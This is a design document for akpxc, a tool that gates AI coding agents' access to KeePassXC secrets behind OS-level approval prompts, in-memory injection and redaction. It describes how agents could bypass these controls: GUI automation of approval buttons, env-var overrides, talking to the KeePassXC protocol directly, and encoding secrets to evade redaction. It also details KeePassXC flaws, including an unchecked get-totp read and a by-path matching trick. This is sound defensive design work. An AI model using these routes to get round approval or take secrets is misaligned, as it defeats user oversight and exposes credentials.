# agent-keepassxc: Design

Status: approved · Last updated: 2026-11-30

This document explains what `agent-keepassxc` (binary: `akpxc`) does, how it is built, and **why** each decision was made. It is written for maintainers and contributors. If you change behaviour, update this document in the same pull request.

---

## 1. Intent

AI coding agents (Claude Code, Codex, Gemini CLI, opencode, …) increasingly need credentials: an API token for `curl`, a username and password for a database, a recovery code. Today people either paste secrets into the chat, put them in `.env` files the agent can read, or give the agent unrestricted CLI access to their password manager. All three leak the secret into the model context, logs, and transcripts.

1Password solved this for its users with per-request approval and runtime injection. KeePassXC users have nothing comparable. `agent-keepassxc` closes that gap:

- The agent can **find** entries in KeePassXC after a one-time approval per session.
- The agent can **request specific fields** (username, password, TOTP, custom attributes) of an entry. Every request needs explicit user approval that the agent cannot click away.
- Approved values are held **in memory only** and are injected into commands the agent runs through `akpxc`. They are **never shown to the agent**, and the command output is redacted.

**Primary goal:** safe handling of KeePassXC secrets by AI agents. When security and convenience conflict, security wins.

## 2. Goals, non-goals, anti-goals

### Goals

1. Agents can search KeePassXC entry metadata (title, URL, UUID) after one approval, valid for 5 minutes per agent session.
2. Agents can request any of: username, password, TOTP, and custom attributes of an entry, and bind each to an environment variable name.
3. Every secret request shows the user **who** asks (agent), **what** (entry title, URL or group, field names), **where to** (env var names), **for how long** (TTL), and the agent's stated reason, and requires approval that cannot be automated by the agent.
4. Secrets are only usable through `akpxc <command>`. The tool injects them as env vars and `{{NAME}}` placeholders and redacts them from stdout/stderr.
5. Secrets expire (default 5 minutes) and can be removed explicitly (`akpxc unenv`).
6. Works on macOS and Linux (tier 1) and Windows (tier 2), using the same KeePassXC integration on all three.
7. Running `akpxc` without arguments prints everything an agent needs to use the tool correctly.

### Non-goals

- Writing to KeePassXC (creating or editing entries). Read-only keeps the attack surface small.
- Supporting KeePass databases without KeePassXC running (no direct KDBX parsing).
- A GUI or tray app.
- Sandboxing the commands the agent runs.

### Anti-goals (would make the project a failure even if it "works")

- Any code path that prints, logs, or writes a secret value to disk.
- A way for the agent to approve its own requests.
- A setting the agent can flip on its own to disable approvals.
- Telling users that redaction makes exfiltration impossible. It does not (see §8).

## 3. Platform support

| Platform | Tier | KeePassXC transport | Approval mechanism | Notes |
|---|---|---|---|---|
| macOS 13+ (arm64, amd64) | 1 | Unix socket in `confstr(_CS_DARWIN_USER_TEMP_DIR)` | LocalAuthentication (Touch ID, Apple Watch, or login password) | Requires cgo; release binary ad-hoc signed (Developer ID signing and notarization planned) |
| Linux (amd64, arm64) | 1 | Unix socket in `$XDG_RUNTIME_DIR/app/org.keepassxc.KeePassXC/` (legacy symlink in `$XDG_RUNTIME_DIR`), Snap: `$SNAP_USER_COMMON` (`~/snap/keepassxc/common`) | polkit (`pkcheck --allow-user-interaction`) with our own action, `auth_self` | Static binary, no cgo. Needs a desktop session with a polkit agent, a Secret Service keyring (GNOME Keyring, KWallet), and our polkit policy, which only root can install (§7.2) |
| Windows 10+ (amd64, arm64) | 2 | Named pipe `org.keepassxc.KeePassXC.BrowserServer_<USERNAME>` | Windows Hello (`UserConsentVerifier`) | Built in CI. No release binaries until the Windows Hello prompt exists, because without a prompt every request would be denied (§7.2) |

Tier 1: every release is tested manually on the platform, and bugs block releases. Tier 2: built in CI, and bugs are fixed on a best-effort basis.

**Why Windows is included at all:** the KeePassXC integration is the same protocol on all three platforms; only the transport (socket vs. named pipe) and the approval prompt differ. Both are small, isolated, per-OS files (see §10). Supporting Windows costs little and widens the audience.

**Minimum KeePassXC version: 2.8.0.** Searching needs the `get-database-entries` request added in 2.8.0 (#7292).

## 4. How we talk to KeePassXC

### 4.1 Options considered

| Option | Search | Per-secret approval | Cross-platform | Verdict |
|---|---|---|---|---|
| **A. KeePassXC browser protocol** (the encrypted socket used by the browser extension) | Yes, metadata only (2.8.0+) | **Enforced by KeePassXC itself** (access dialog) | Same protocol everywhere | **Chosen** |
| B. Parse the KDBX file directly (Go library) | Full | Must be built by us; the tool would hold the master password | Yes | Rejected: we would become a password manager, and a single bug exposes the whole database |
| C. Wrap the official `keepassxc-cli` | Full | None; the master password must be stored where the agent can read it | Yes | Rejected: the agent could run `keepassxc-cli` directly |
| D. Secret Service over D-Bus | Yes | Yes | Linux only | Rejected as primary; possible future Linux-only backend |

### 4.2 Why the browser protocol

The decisive property: **the secret-release decision happens inside KeePassXC, not inside our tool.** An agent runs as the same OS user as `akpxc`. It can read our config, impersonate our client, or talk to the KeePassXC socket directly. Any check that lives only in our code can be bypassed. With the browser protocol, an agent that bypasses `akpxc` still faces KeePassXC's own access dialog before receiving any password.

The flip side, stated plainly: **our own prompt can never be a hard boundary against a hostile agent.** An agent that deliberately wants to bypass `akpxc` can do what `akpxc` does and speak the protocol itself. Our prompt exists for informed consent (field-level detail) and to stop cooperative or over-eager agents. The hard boundary is KeePassXC's dialog. This is why §8.2 warns against "Remember" and "Always allow access".

### 4.3 Protocol facts we rely on (verified against KeePassXC 2.8.0 source and a live 2.8.0 spike)

- Messages are JSON, encrypted with NaCl `crypto_box` (X25519 + XSalsa20-Poly1305). Go: `golang.org/x/crypto/nacl/box`.
- **Framing:** raw JSON objects on the socket, no length prefix. The `change-public-keys` reply carries `version` (e.g. `"2.8.0"`). Error replies are unencrypted `{action, errorCode (string), error}` with no `nonce` and no `message`. In a successful reply the outer nonce is the request nonce incremented as a little-endian integer; the decrypted inner object also carries `nonce`, `version`, `hash`, and `success`.
- **Unrelated replies:** `akpxc` skips replies whose `action` differs from the request (KeePassXC may broadcast `database-locked`/`database-unlocked` messages to connected clients), at most 16 per request. A single reply larger than 16 MiB is an error. After either, the connection is closed and dialled again.
- **Same-connection association:** `get-database-entries` and `get-logins` fail with error 8 ("KeePassXC association failed") unless `associate` or `test-associate` succeeded earlier **on the same connection**. Every new connection runs `test-associate` first.
- **Association**: the client sends an identification public key; KeePassXC asks the user to name the connection and returns a database ID. Note: only the *public* identification key is checked, and it is also stored in the database's custom data. Possession of the association data is therefore **not** a strong secret (see §8).
- **`get-database-entries`** (2.8.0+): returns `title`, `uuid`, `url` of all entries (recycle bin excluded). No passwords. **No KeePassXC dialog.** Disabled by default; the user must enable "Allow limited access to all entries in connected databases (ignores site access restrictions)" in KeePassXC → Settings → Browser Integration → Advanced (`Browser/AllowGetDatabaseEntriesRequest`). With the setting off the reply is error 19 ("Access to all entries is denied"). On success the inner object has `entries: [{title, url, uuid}]`; `uuid` is 32 lower-case hex characters. No group. Source: `src/browser/BrowserAction.cpp`, `BrowserService::getDatabaseEntries`.
- **`associate`** shows KeePassXC's dialog. The returned `id` is the name the user typed; the inner reply also has `hash` (the database hash).
- **`get-logins`** with URL `keepassxc://by-uuid/<32 hex>` or `keepassxc://by-path/<path>` selects exactly one entry (`BrowserService::shouldIncludeEntry`). The path is the group path below the root plus the title, joined by `/`, no leading slash (e.g. `Internet/GitHub`). Titles may contain `: `. KeePassXC matches with `url.endsWith("by-path/" + entry->path())` on the raw string, so `keepassxc://by-path/Harmless/x/by-path/Banking/Admin` selects `Banking/Admin`. `akpxc` therefore rejects refs containing `keepassxc:`, `by-path/` or `by-uuid/`, and checks that the returned entry is the one requested (D28).
- **Deny and not found:** if the user clicks Deny in KeePassXC's access dialog, the reply is a success with `count: 0` and empty `entries` (not error 15). A nonexistent UUID gives error 15 ("No logins found") with no dialog. Both map to one error in `akpxc` (denied or not found).
- **Locked database:** every request (`test-associate`, `get-database-entries`, `get-logins`) returns error 1 ("Database not opened") immediately. `"triggerUnlock": "true"` inside the encrypted message has no effect. In the **outer** (unencrypted) object of `test-associate` it makes KeePassXC show its unlock window, but the reply is still error 1 at once; it does not wait. So on error 1 `akpxc` sends one `test-associate` with the outer `triggerUnlock` (at most once per 10 seconds per connection, so a polling agent cannot keep raising the window), then fails with exit 4 and tells the agent to ask the user to unlock KeePassXC and retry.
- **Access dialog**: for an entry not yet allowed, KeePassXC shows its access dialog, unless the user enabled "Always allow access" (`Browser/AlwaysAllowAccess`, default off) or previously ticked "Remember" for that entry and host.
- **What `get-logins` returns per entry** (`BrowserService::prepareEntry`; reply shape `{count, entries, hash, id, success, version, nonce}`): `login`, `password`, `name`, `uuid`, `group`, `totp` (current code, if configured), `expired` (absent when the entry is not expired), and `stringFields` = a list of single-key objects, `[{"KPH: <name>": value}]`, **only custom attributes whose name starts with `KPH: `**, and only if "Return advanced string fields" is enabled (`Browser/SupportKphFields`, default on).
  - Consequence 1: **KeePassXC approves whole entries, not fields.** Field-level selection is done by `akpxc` (§6.3).
  - Consequence 2: **custom attributes must be named `KPH: <name>`** to be reachable (e.g. `KPH: Recovery Code`). Notes and attachments are not reachable. See §13 for the planned upstream improvement.
- **Entries without a URL crash KeePassXC 2.8 (D39):** after the access dialog, `BrowserService::findEntries` sorts the allowed entries with `sortPriority(entry->getAllUrls(), …)`, which ends in `*std::max_element(priorityList.begin(), priorityList.end())`. For an entry with no URL and no additional URLs (`KP2A_URL*`) the list is empty, and with Qt 6 an empty `QList` has a null data pointer, so KeePassXC dies with SIGSEGV at address 0 (crash reports: faulting `ldr w19, [x19]` with `x19 = 0` right after the inlined loop). Allow crashes; Deny does not (nothing to sort); a remembered or "Always allow" entry crashes without a dialog. Browsers rarely hit it because a URL-less entry matches no website, but `by-uuid`/`by-path` select it. Upstream: keepassxreboot/keepassxc#13865, fix in PR #13887 (milestone 2.8.1, not merged as of 2026-12-04). So before every `get-logins`, `akpxc` fetches `get-database-entries` and refuses the ref unless every entry it may select has a URL: the entry with that UUID, or for a path every entry whose title ends the path (the list has no groups, so this may also refuse for a same-titled entry elsewhere). A ref not in the list fails too (it may be in another open database, which the list does not cover). With the list disabled (error 19), `env` fails before the prompt.
- **`get-totp` by UUID has no access check** in 2.8.0 (`BrowserAction::handleGetTotp`). Any associated client can read current TOTP codes of any entry without a dialog. `akpxc` never uses `get-totp`; it reads TOTP from the approved `get-logins` response. We should report this upstream responsibly.
- **Multiple databases:** each database has its own association (stored in the database's custom data). `get-logins` takes a list of association keys and searches every open, associated database if "Search in all opened databases" is on (`searchInAllDatabases`), else only the active one. `get-database-entries` always covers only the **active** database (`BrowserService::getDatabase`).
- KeePassXC shows only **one access dialog at a time** (`m_dialogActive`); a concurrent `get-logins` returns nothing. The daemon therefore serializes all KeePassXC requests.

## 5. Architecture

```
 agent shell call                    per-user daemon (akpxc daemon)              KeePassXC
┌──────────────────┐  unix socket / ┌──────────────────────────────────┐ socket/ ┌──────────┐
│ akpxc <subcmd>   │  named pipe    │ session table (per agent)        │  pipe   │ browser  │
│ akpxc curl ...   │◀──────────────▶│  - search grant (expiry)         │◀──────▶│ protocol │
└──────────────────┘  (0700 / ACL)  │  - secrets: NAME → value, expiry │ NaCl box└──────────┘
         │                          │ KeePassXC client (serialized)    │
         │ spawns child with env,   │ approval prompts (OS-native)     │
         ▼ redacts its output       └──────────────────────────────────┘
   curl, psql, ...
```

### 5.1 Why a daemon

Every agent tool call is a new process. Secrets and search grants must survive between calls but must never touch disk. A small per-user daemon holding them in memory is the simplest design that satisfies both. Alternatives rejected:

- Encrypted state file with a key in the OS keychain: secrets would touch disk, and the agent can call the keychain through our binary anyway.
- Exporting env vars into the agent's shell: the agent could read them (`echo $X`), which defeats the purpose.

The daemon listens on a user-private socket (`0700` directory; on Windows a pipe with a DACL for the current user only). Memory holding secrets is zeroed on removal on a best-effort basis (Go cannot guarantee this; see §8).

### 5.1.1 Who starts the daemon: an OS user service

`akpxc setup` installs the daemon as a **user-level service started at login**, outside any agent:

| OS | Mechanism |
|---|---|
| macOS | launchd LaunchAgent `~/Library/LaunchAgents/io.github.agentkeepassxc.daemon.plist` |
| Linux | systemd user unit `~/.config/systemd/user/agent-keepassxc.service` |
| Windows | Task Scheduler task "at logon" for the current user |

`akpxc setup service uninstall` removes it. The daemon runs `akpxc daemon` with an absolute binary path and a clean environment (no inherited `PATH` tricks, no `LD_PRELOAD`/`DYLD_*`). It calls external helpers such as `pkcheck` by absolute path.

**Why a service and not "the first `akpxc` call starts it":**

- **Sandboxed agents.** Claude Code, Codex, and similar tools can run commands in an OS sandbox that blocks unknown sockets. A daemon started from inside the sandbox inherits it and often cannot reach KeePassXC or show the OS prompt. A service lives outside, so the user only has to allow **one** socket path in the agent's sandbox settings. The docs list the setting for each supported agent.
- **No agent-controlled environment.** A daemon started by the agent inherits the agent's environment and can be fed a fake `pkcheck` or injected libraries.

**Fallback:** if no service is installed, the first `akpxc` call starts the daemon itself and prints a one-line warning to stderr recommending `akpxc setup`. The fallback daemon exits after 10 minutes without sessions. Inside a sandbox the fallback usually fails; the error then points to `akpxc setup`. If the service is installed (the LaunchAgent plist or the systemd unit exists) but its daemon does not answer yet, `akpxc` waits up to 3 seconds for it and then fails with exit 4 (run mode: 125). It never starts a fallback then, because that would race the service's daemon for the lock (D31).

**Service install:** each daemon writes its pid into `daemon.lock` after taking the lock. `akpxc setup service install` unloads the old service, stops a daemon that still holds the lock (a fallback; it must run a binary named `akpxc`), loads the service, and reports success only once the socket answers from the pid `launchctl print` (macOS) or `systemctl --user show` (Linux) reports, waiting up to 3 seconds.

**Linux unit:** `ExecStart` runs `/usr/bin/env -i` with only `HOME`, a fixed `PATH`, and the locale variables (`LANGUAGE`, `LC_ALL`, `LC_MESSAGES`, `LANG`) that `setup` found, so the prompt uses the user's language (D33). A systemd user service would otherwise inherit the user manager's environment, which any process of the user can change with `systemctl --user set-environment`. `StandardOutput` and `StandardError` are `null`, so nothing reaches the journal on disk. `Restart=on-failure`: a daemon that finds another one running exits 0 and is not restarted (D35).

**Client check:** before sending a request, `akpxc` verifies that the process behind the daemon socket runs as the same user and from the same binary path. This stops a stray process that squats the socket path.

**Upgrade:** every second the daemon compares the file at the path it was started from (`argv[0]`: Homebrew's `opt` link, `/usr/bin/akpxc`) with the file that was there at start (device, inode, size, modification time). Once another file is there, the daemon zeroes its secrets and exits with code 1. launchd (`KeepAlive`) or systemd (`Restart=on-failure`) then starts the new binary; without a service, the next client starts a new fallback daemon. A missing file counts as mid-upgrade and is checked again a second later. While the old daemon still answers, the client check fails, so the client retries for up to 3 seconds before it reports exit 4. Approved secrets do not survive an upgrade (D38).

### 5.2 Sessions

A **session** is one running agent instance. Grants and secrets belong to a session and are never visible to other sessions.

- The daemon identifies the caller from the socket's peer credentials, which the caller cannot forge: `LOCAL_PEERPID` (macOS), `SO_PEERCRED` (Linux), `GetNamedPipeClientProcessId` (Windows).
- It walks the process tree upward to the first process whose executable matches a known agent (`claude`, `codex`, `gemini`, `opencode`, `cursor-agent`, `aider`, `goose`, `amp`, …; the list lives in code). Detection uses `argv[0]` as well as the executable path, because some agents run from versioned executables (Claude Code's executable is `~/.local/share/claude/versions/<version>`; `argv[0]` is `~/.local/bin/claude`). If none matches, the session is the grandparent of `akpxc` (the process that spawned the agent's shell).
- Session key = `(pid, process start time)`, so PID reuse cannot inherit a session.
- The daemon answers only peers with its own uid, and rejects a peer whose process started after the daemon accepted the connection (the PID was reused). On Linux, start times are `btime` (whole seconds) plus clock ticks, so the daemon takes the accept time from the same base (`btime` plus `CLOCK_BOOTTIME`). Otherwise a process started up to a second after accept would look older (D36).
- When the session process exits, the daemon drops everything belonging to it (liveness check every 15 seconds).
- Every approval prompt shows where the request comes from:
  - the **agent** (e.g. Claude Code, Codex), detected from the session process's executable path and arguments;
  - the **host app** it runs in (e.g. T3 Code, Ghostty, VS Code), the first GUI app further up the process tree;
  - the agent's **working directory** (usually the project). The daemon reads the current directory of the calling `akpxc` process from the kernel (`proc_pidinfo` on macOS, `/proc/<pid>/cwd` on Linux); the request carries none. If it cannot be read, the prompt shows no directory (D30).

  Example: `Claude Code (T3 Code, ~/git/shop)`, or `Claude Code (~/git/shop)` without a host app. Unknown agents are shown as `unknown agent <process name> (pid <n>, <host app>, <cwd>)`, e.g. `unknown agent zsh (pid 42, ~/git/shop)`.
- This is informational. A hostile agent can rename its executable, so the label is not a security boundary. The approval itself is (§7).

## 6. Command-line interface

Binary name: `akpxc`. Reserved subcommands: `search`, `env`, `unenv`, `status`, `setup`, `daemon`, `version`, `help`. Anything else is a command to run (§6.4). To run a program whose name collides with a subcommand, use `akpxc -- <program>`.

### 6.1 `akpxc` (no arguments) and `akpxc help`

Prints the agent guide (`docs/agent-guide.md`, embedded into the binary with `go:embed`). Exit code 0.

**Why:** agents discover tools by running them. The cheapest reliable way to teach an agent the rules is to print them on the first, most likely call. The same file is published on the homepage, so there is one source of truth.

### 6.2 `akpxc search <query> [--json]`

- First call in a session triggers an approval prompt: "*allow Claude Code (T3 Code, ~/git/shop) to search entry titles and URLs in KeePassXC for 5 minutes*" (macOS prepends "akpxc is trying to " and appends the final period, §7.2). After approval, searches are free for 5 minutes. After expiry, the next search prompts again.
- Search needs KeePassXC's "Allow limited access to all entries in connected databases" setting, and so does `env` (D39).
- Fetches `get-database-entries` **before** the prompt, so a locked or closed KeePassXC, or one with searching disabled, fails at once without a prompt (D29). The list is filtered and returned only after approval and dropped if the user denies.
- Filters locally (case-insensitive substring on title and URL host), prints `uuid`, `title`, `url` (tab-separated, or JSON with `--json`). The daemon cuts every URL to its host before matching and before answering, and drops it if it contains `@`: a URL may carry a username or password, which a query could otherwise probe character by character.

**Why a grant instead of a prompt per search:** search results contain no secrets, and agents often refine queries. A prompt per search would train users to approve blindly, which hurts security more than a short grant.

### 6.3 `akpxc env NAME=REF:FIELD [NAME=REF:FIELD ...] [--ttl DURATION] [--reason TEXT]`

Requests secrets and binds them to names for this session.

- `REF` is an entry UUID (from `search`) or an entry path (`/Group/Title`, sent as `keepassxc://by-path/Group/Title`). Paths work without a search grant. A ref containing `keepassxc:`, `by-path/` or `by-uuid/` is a usage error (exit 2), and so is a path longer than 60 characters: the prompt never cuts a path, because the cut would hide the title (D28).
- `FIELD` is `username`, `password`, `totp`, or the name of a custom attribute **without** the `KPH: ` prefix (e.g. `Recovery Code`; quote it).
- `NAME` must match `^[A-Z_][A-Z0-9_]*$` and must not shadow critical variables (`PATH`, `HOME`, `LD_*`, `DYLD_*`, …).
- `--ttl` defaults to `5m`. The maximum is `60m` (configurable only in the admin config, §7.3). The TTL is absolute from approval. Use does not extend it, so a busy agent loop cannot keep a secret alive forever.
- `--reason` is optional free text, capped at 100 characters in the prompt. The prompt labels it *"Reason given by the agent (unverified)"*.
- Without arguments, `akpxc env` lists active names with remaining TTL. **It never prints values.**

**Flow for one call:**

0. **Readiness check:** the daemon sends a fresh `test-associate` (never `get-logins`), then `get-database-entries`. If KeePassXC is not running, locked (the unlock window is shown), not connected, or has entry listing disabled, the call fails with exit 4 and **no prompt** (D29, D39). If another request is talking to KeePassXC for more than 500 ms, the `test-associate` is skipped and that request reports any problem. A lock during the prompt still fails the `get-logins` afterwards with exit 4.
1. The daemon resolves what to show for each entry **without releasing any secret**. For a UUID it shows title and URL from `get-database-entries` (no secrets, no KeePassXC dialog; the group is not available there). For a path it shows the path, which includes the group.
2. **Approval prompt (ours, §7):** one prompt per `env` call, covering all entries and fields in it, for example:

   ```
   allow Claude Code (T3 Code, ~/git/shop) to read these KeePassXC fields for 5 minutes:

   GitHub — github.com
      username as GH_USER
      password as GH_PASS
   AWS prod — console.aws.amazon.com
      Recovery Code as AWS_RC
   TOTP codes expire after about 30 seconds

   Reason given by the agent (unverified): push release tag
   ```

   An entry referenced by UUID is shown as `{title} — {host}`. Only the URL's host is shown, and only when the URL contains no "@" (which could be a username or password); otherwise just the title. An entry referenced by path is shown as its path (`Internet/GitHub`). The TOTP line appears only when `totp` is requested; it has no period of its own, because macOS adds one when it is the last line. The reason line appears only when `--reason` is given; one trailing period is dropped because macOS adds its own.

   macOS shows this after "akpxc is trying to " (§7.2). This is where you deny a request that asks for more fields than needed (e.g. a recovery code when username and password suffice).
3. **KeePassXC access dialog:** `get-logins` per entry. KeePassXC shows its own dialog unless the entry is remembered (§8.2 explains why we keep this second step). Before each `get-logins` the daemon checks the entry list again: an entry without a URL fails with exit 1 and a ref not in the active database with exit 3, both without `get-logins`, because KeePassXC 2.8 crashes on entries without a URL (§4.3, D39). For a UUID ref, or in a session with a search grant, the daemon already denies an entry without URL before the prompt (step 0), with a link to the KeePassXC issue: the agent could see the missing URL anyway. A path in a session without a grant is checked only after approval: before it, the error would tell the agent which titles exist.
4. The daemon checks that KeePassXC returned the requested entry: the same UUID, or for a path the same title and group name. Otherwise it zeroes the reply, stores nothing, and fails with exit 1 (D28).
5. The daemon keeps **only the requested fields** and discards the rest of the response immediately.
6. If a requested field does not exist, the call fails and lists the entry's available field **names** (never values).

Output: `GH_USER, GH_PASS set for 5m (values hidden)`.

**TOTP:** KeePassXC only returns the current code, not the TOTP seed. A `totp` value therefore expires when the code does (about 30 seconds), regardless of `--ttl`, and the prompt says so. Agents request TOTP right before the command that needs it. Re-fetching a fresh code would trigger KeePassXC's dialog again and pull the whole entry back into memory, so we do not do it automatically.

### 6.4 `akpxc [--] <program> [args...]`

Runs a program with the session's secrets.

- Every active secret is set as an environment variable of the child.
- `{{NAME}}` in any argument is replaced by the secret's value. Placeholders are needed because the agent's shell expands `$NAME` **before** `akpxc` runs; it is unset there and becomes an empty string. `{{…}}` is not special in sh/bash/zsh. Agents are told to single-quote arguments that contain placeholders anyway.
- An unknown `{{NAME}}` is an error (exit 125); nothing runs.
- stdout and stderr are piped through the redactor (§6.6). stdin is passed through. Signals are forwarded. The child's exit code is returned unchanged.
- Because output is piped, the child does not see a TTY. Some programs change formatting; this is accepted.

### 6.5 `akpxc unenv NAME... | --all`

Removes secrets from the session immediately. **Why** both TTL and `unenv`: TTL is the safety net if the agent forgets; `unenv` lets a well-behaved agent clean up right after use. The agent guide tells agents to call `unenv` when done.

### 6.6 Redaction

For every active secret value `v` the redactor matches:

- `v` itself
- base64 (standard and URL alphabet, with and without padding) of `v`
- base64 of `a:b` for every pair of active secrets in the session (HTTP Basic auth: `curl -v` prints `Authorization: Basic base64(user:pass)`)
- percent-encoding (URL) of `v`
- JSON-escaped `v`
- hex of `v` (lower and upper case)

Every byte covered by any match is redacted. Overlapping matches, also chains of them, become one `[REDACTED:NAME]` marker named after the longest match in the run; adjacent matches keep separate markers. Matching is streaming. The redactor holds back the last `longest pattern − 1` bytes, plus any run of overlapping matches that reaches into them, so that matches split across reads are caught, and flushes on stream end. A run longer than 4 KiB gets its marker early so the buffer stays bounded. **All** requested values are redacted, including short ones like usernames. Readability loses to safety.

**Why this list and no more:** these are the encodings that real tools print by accident (verbose HTTP clients, JSON dumps, URLs). Deliberate transformations (`rev`, `base32`, splitting) cannot be caught by any redactor. That is a threat-model limit (§8), not a bug.

### 6.7 `akpxc setup`, `akpxc status`, `akpxc version`

- `setup`: one command that does everything. It is idempotent and guides the user step by step:
  1. installs or updates the daemon service (§5.1.1);
  2. connects to the **currently active database** with `associate` (KeePassXC asks the user to name the connection); skipped if the active database is already connected;
  3. checks the KeePassXC version (≥ 2.8.0), that browser integration is enabled, that the socket is reachable, whether "Allow limited access to all entries in connected databases" is on (`search` and `env` need it, D39; if off, `check` fails), and prints a reminder to keep "Always allow access" off (the protocol cannot report it). It runs after the connection step so it reflects the new connection;
  4. prints the socket path to allow in sandboxed agents.

  **Subcommands** for managing parts on their own. `setup` without a subcommand runs all steps.

  | Command | What it does |
  |---|---|
  | `akpxc setup` | All steps above, guided; safe to run again |
  | `akpxc setup check` | Diagnoses everything (KeePassXC version, settings, socket, service, connections) and changes nothing |
  | `akpxc setup service install \| uninstall \| status` | Manages the daemon service |
  | `akpxc setup db add` | Connects the database that is active in KeePassXC |
  | `akpxc setup db list` | Lists connections (name, database hash, date) |
  | `akpxc setup db remove <name>` | Removes a connection locally; the docs explain how to remove it in KeePassXC too |
  | `akpxc setup sandbox [agent]` | Prints the socket path and the exact sandbox setting for Claude Code, Codex, … |

  **Multiple databases:** run `akpxc setup db add` (or `akpxc setup`) with another database active in KeePassXC. Each run **adds** a connection; nothing is replaced. Lookups send all connections' keys, so every open, connected database can answer (with KeePassXC's "Search in all opened databases" on). Search covers only the database that is active in KeePassXC, a protocol limit (§4.3).

  **Why add instead of switch:** the protocol is built for several associations, so supporting them costs a list instead of a single value. Switching would force users to re-run `setup` whenever they change tabs in KeePassXC.
- `status`: daemon state, session, search grant expiry, secret names with TTL, KeePassXC lock state.

### 6.8 Exit codes

| Code | Meaning |
|---|---|
| 0 | Success |
| 1 | General error |
| 2 | Usage error |
| 3 | Denied by the user (our prompt or KeePassXC), or no approval prompt can be shown (D12) |
| 4 | KeePassXC not running, locked, or not associated (run `akpxc setup`) |
| 5 | Approval timed out (60 s) |
| 125 | `akpxc` failed before starting the program (run mode only) |
| other | Run mode: the program's own exit code |

Errors go to stderr, prefixed `akpxc:`, with a single concrete next step for the agent.

## 7. Approval prompts

### 7.1 Requirement

The agent must not be able to approve its own request: not by clicking, typing, screen reading, or accessibility automation (e.g. `cua-driver`, `agent-device`, AppleScript System Events).

### 7.2 Decision: use the OS's own user-verification prompt

| OS | Mechanism | Why the agent cannot approve it |
|---|---|---|
| macOS | `LAContext.evaluatePolicy(.deviceOwnerAuthentication, localizedReason:)`. Touch ID first; macOS falls back to Apple Watch or the login password by itself (e.g. lid closed, no Touch ID) | System-owned UI. It needs a finger, a watch, or the user's login password, none of which the agent has. `akpxc` never sees the password; macOS checks it |
| Linux | `pkcheck --allow-user-interaction --process <daemon pid>` for the user's own action `io.github.agentkeepassxc.approve.u<uid>` (`auth_self`, never `auth_self_keep`); the request text is passed as the `polkit.message` detail and replaces the action's message | The polkit agent asks for the user's password or fingerprint (PAM / fprintd) |
| Windows | `UserConsentVerifier.RequestVerificationAsync(message)` (Windows Hello) | Needs PIN, face, or fingerprint |

The request summary (agent, entries, fields, env names, TTL, reason) is the prompt's message text. On macOS it is shown inside macOS's own sentence, in the user's macOS language: `APP_ASKING_AUTH` in coreautha's `UIAgent.loctable`, for example "%@ is trying to %@." in English or "„%@“ möchte %@." in German, with `akpxc` as the first `%@` and our text as the second. "Enter the password for the user "<full name>" to continue with akpxc." follows. Spikes on macOS 27.2 showed that this sentence follows the system language, not the calling process: neither `-AppleLanguages` nor an embedded Info.plist with other localizations changed it. The text is therefore written to continue that sentence (D21), in the same language: akpxc uses the user's first preferred language if `internal/approve/locales/` has it, else English (D33). macOS truncates the prompt text after about 22 wrapped lines (~470 characters, measured on macOS 27.2), so akpxc rejects requests whose prompt text would exceed 400 characters or about 20 wrapped lines and asks the agent to split them (D22). The line estimate uses 26 columns per line and includes macOS's sentence in the chosen language. Latin, Cyrillic, Greek, and Devanagari letters count as one column; everything else (CJK, Hangul, fullwidth forms, emoji, symbols) counts as two, because undercounting would let macOS cut the TTL and reason off.

**Linux details.** polkit accepts details only from root or from an *action owner*, listed in the action's `org.freedesktop.policykit.owner` annotation ("Only trusted callers (e.g. uid 0 or an action owner) can use CheckAuthorization() and pass details"). A packaged, static policy cannot know the users, so each user gets their own action, `io.github.agentkeepassxc.approve.u<uid>`, whose policy names only them as owner (`unix-user:<uid>`). `akpxc setup polkit` prints it, and the user installs it with `akpxc setup polkit | sudo tee /usr/share/polkit-1/actions/io.github.agentkeepassxc.approve.u<uid>.policy >/dev/null`. Only `tee` runs as root. One file per user means nothing is merged: `tee` cannot truncate another user's entry while `akpxc` reads it. `akpxc setup check` compares the installed file with the expected one. Without the policy the daemon denies with exit 4 and asks for `akpxc setup` (D34). Defaults: `allow_any` and `allow_inactive` are `no` (SSH sessions and locked screens get no prompt), `allow_active` is `auth_self`. The dialog text is the same sentence macOS shows ("akpxc is trying to …."), in the language from the daemon's locale. `<` and `>` become `‹` and `›`, and `$(` becomes `$ (`: Qt-based agents may render text that looks like HTML as rich text, and polkit expands `$(key)` from details. The daemon is the subject: polkit resolves the session of a systemd user service to the user's display session. `pkcheck` runs by absolute path with only `PATH` in its environment. On timeout the daemon kills `pkcheck`, and polkit cancels the dialog of the vanished caller. The prompt is denied without a polkit agent (exit 2: `ErrUnavailable`), on "not authorized" (exit 1), when dismissed (exit 3), and on any other code.

**Why not our own dialog window with a "do not capture" flag** (`NSWindow.sharingType = .none`, `SetWindowDisplayAffinity`)? Capture exclusion is not uniformly honoured by all capture APIs and offers no protection against clicking. A plain "Allow" button can be pressed by accessibility automation. OS user verification solves the actual problem, and since **prompts never contain secret values**, a screen recording of a prompt leaks nothing.

**Why not a plain Yes/No dialog:** a button is exactly what GUI-automation tools (`cua-driver`, `agent-device`, AppleScript System Events, Linux `xdotool`) click. An agent with such a tool could approve its own requests. Touch ID or the password costs the user about a second and closes that hole. A Yes/No mode is not offered, not even as an option, because users would pick it without knowing what they give up.

**If no prompt can be shown** (headless Linux without a polkit agent, SSH session): the request is **denied** (exit 3). We never fall back to a terminal prompt, because the terminal belongs to the agent.

Prompt timeout: 60 seconds, then the request is denied (exit 5).

### 7.3 `SUPER_DANGEROUS_SKIP_APPROVAL`

For users who knowingly want no prompts from `akpxc`.

- Read **only** from the admin config: `/etc/agent-keepassxc/config.toml` (macOS, Linux) or `%ProgramData%\agent-keepassxc\config.toml` (Windows). The file must be owned by root/Administrators and not writable by others; otherwise it is ignored and `akpxc status` says why.
- **Deliberately not an environment variable or user config.** The agent runs as the user and controls its own environment and the user's files. An over-eager agent that hits a prompt would happily prefix its next command with an env var to "unblock itself". Requiring admin rights (sudo password) keeps the switch in human hands. This does not stop a deliberately hostile agent (§4.2), but it stops the common case.
- Effect: skips **our** prompts (search grant and `env`). It does **not** skip KeePassXC's access dialog. Users who want zero prompts must also enable "Always allow access" in KeePassXC, which the docs describe with a clear warning.
- While active, `akpxc` prints a one-line warning to stderr on every call and shows it in `status`.

The same admin config holds other limits that the agent must not change: `max_ttl` and the search grant duration.

## 8. Threat model

### 8.1 Assets and actors

